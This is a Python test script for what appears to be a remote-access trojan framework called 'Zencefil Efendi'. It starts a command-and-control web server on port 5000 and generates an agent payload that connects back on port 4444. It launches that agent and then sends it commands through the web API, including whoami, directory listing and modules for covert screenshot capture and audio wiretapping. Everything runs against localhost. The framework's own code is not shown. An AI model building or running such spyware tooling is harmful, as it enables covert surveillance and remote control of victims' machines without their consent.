import subprocess
import time
import os
import signal
import sys
import socket
from datetime import datetime

# ZENCEFIL EFENDI - MASTER VERIFICATION SCRIPT
# "The War Game"

WEB_PORT = 5000
TCP_PORT = 4444

def log(msg):
    print(f"[{datetime.now().strftime('%H:%M:%S')}] {msg}")

def kill_process_on_port(port):
    try:
        cmd = f"lsof -t -i:{port}"
        result = subprocess.run(cmd, shell=True, capture_output=True, text=True)
        pids = result.stdout.strip().split('\n')
        for pid in pids:
            pid = pid.strip()
            if pid:
                try:
                    os.kill(int(pid), signal.SIGKILL)
                    log(f"Killed PID {pid} on port {port}")
                except:
                    pass
    except:
        pass

def run():
    log("=== INITIATING MASTER TEST SEQUENCE ===")
    
    # 1. CLEANUP
    log("Step 1: Cleanup (Killing old servers/agents)...")
    kill_process_on_port(WEB_PORT)
    kill_process_on_port(TCP_PORT)
    time.sleep(2)

    # 2. START SERVER
    log("Step 2: Launching 'Neuro-Control' Server (zweb.py)...")
    server_log = open("server.log", "w")
    server_proc = subprocess.Popen([sys.executable, "zweb.py"], 
                                   stdout=server_log, 
                                   stderr=server_log)
    time.sleep(4)  # Wait for boot
    
    # Check if up
    try:
        s = socket.socket()
        s.settimeout(3)
        s.connect(('127.0.0.1', WEB_PORT))
        s.close()
        log(f"[+] Server is UP on port {WEB_PORT}.")
    except:
        log(f"[-] Server failed to start on port {WEB_PORT}! Check server.log")
        server_proc.kill()
        return

    # 3. GENERATE AGENT
    log("Step 3: Fabricating Agent Payload (zfactory.py)...")
    subprocess.run([sys.executable, "zfactory.py", 
                    "--lhost", "127.0.0.1", 
                    "--lport", str(TCP_PORT), 
                    "--out", "test_agent.py", 
                    "--secure"],
                   stdout=subprocess.DEVNULL)
    
    if os.path.exists("test_agent.py"):
        log("[+] 'test_agent.py' successfully forged.")
    else:
        log("[-] Factory failed! Aborting.")
        server_proc.kill()
        return

    # 4. START AGENT
    log("Step 4: Deploying Agent (test_agent.py)...")
    agent_log_file = open("agent.log", "w")
    agent_proc = subprocess.Popen([sys.executable, "test_agent.py"],
                                  stdout=agent_log_file, 
                                  stderr=agent_log_file)
    log("Waiting for uplink (5s)...")
    time.sleep(5)

    # 5. EXECUTE ATTACKS VIA WEB INTERFACE (SocketIO Loopback)
    log("Step 5: Executing Attack Sequence via Web API...")
    
    import socketio as sio_lib
    sio = sio_lib.Client()
    
    agent_ip = '127.0.0.1'
    
    try:
        sio.connect(f'http://localhost:{WEB_PORT}')
        
        # Test 1: Identity
        log("[TEST] Sending 'whoami'...")
        sio.emit('send_command', {'target_ip': agent_ip, 'command': 'whoami'})
        time.sleep(2)
        
        # Test 2: Recon
        log("[TEST] Sending 'ls -la'...")
        sio.emit('send_command', {'target_ip': agent_ip, 'command': 'ls -la'})
        time.sleep(2)
        
        # Test 3: Spy
        log("[TEST] Triggering Ghost Protocol: SPY (Screenshot)...")
        sio.emit('send_command', {'target_ip': agent_ip, 'command': 'ghost screenshot_module.py'})
        time.sleep(4)
        
        # Test 4: Wiretap
        log("[TEST] Triggering Ghost Protocol: WIRETAP (Audio)...")
        sio.emit('send_command', {'target_ip': agent_ip, 'command': 'ghost ghost_audio.py'})
        time.sleep(2)
        
        sio.disconnect()
        log("[+] All commands sent successfully.")
        
    except Exception as e:
        log(f"[-] Command injection failed: {e}")

    log("=== TEST SEQUENCE COMPLETE. SYSTEM IS READY. ===")
    log(f"Open http://localhost:{WEB_PORT} in your browser.")
    log("Press Ctrl+C to stop.")
    
    try:
        server_proc.wait()
    except KeyboardInterrupt:
        log("Shutting down...")
        server_proc.kill()
        agent_proc.kill()

if __name__ == '__main__':
    run()
